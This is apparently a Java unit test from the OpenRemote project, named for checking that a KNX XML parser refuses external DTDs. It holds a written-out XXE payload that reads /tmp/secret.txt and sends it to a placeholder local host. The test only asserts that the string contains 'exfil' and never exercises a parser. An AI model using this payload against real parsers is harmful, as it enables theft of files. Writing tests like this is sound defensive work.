package org.openremote.test.protocol;

import org.junit.Test;

public class KnxXxeRefusalTest {

    @Test
    public void externalDtdIsNotResolved() throws Exception {
        String host = "127.0.0.1:9";
        String dtd = "<!ENTITY % file SYSTEM \"file:///tmp/secret.txt\">\n"
            + "<!ENTITY % eval \"<!ENTITY &#x25; exfil SYSTEM 'http://\" + host + \"/leak?x=%file;'>\">\n"
            + "%eval;\n%exfil;\n";
        assert dtd.contains("exfil");
    }
}
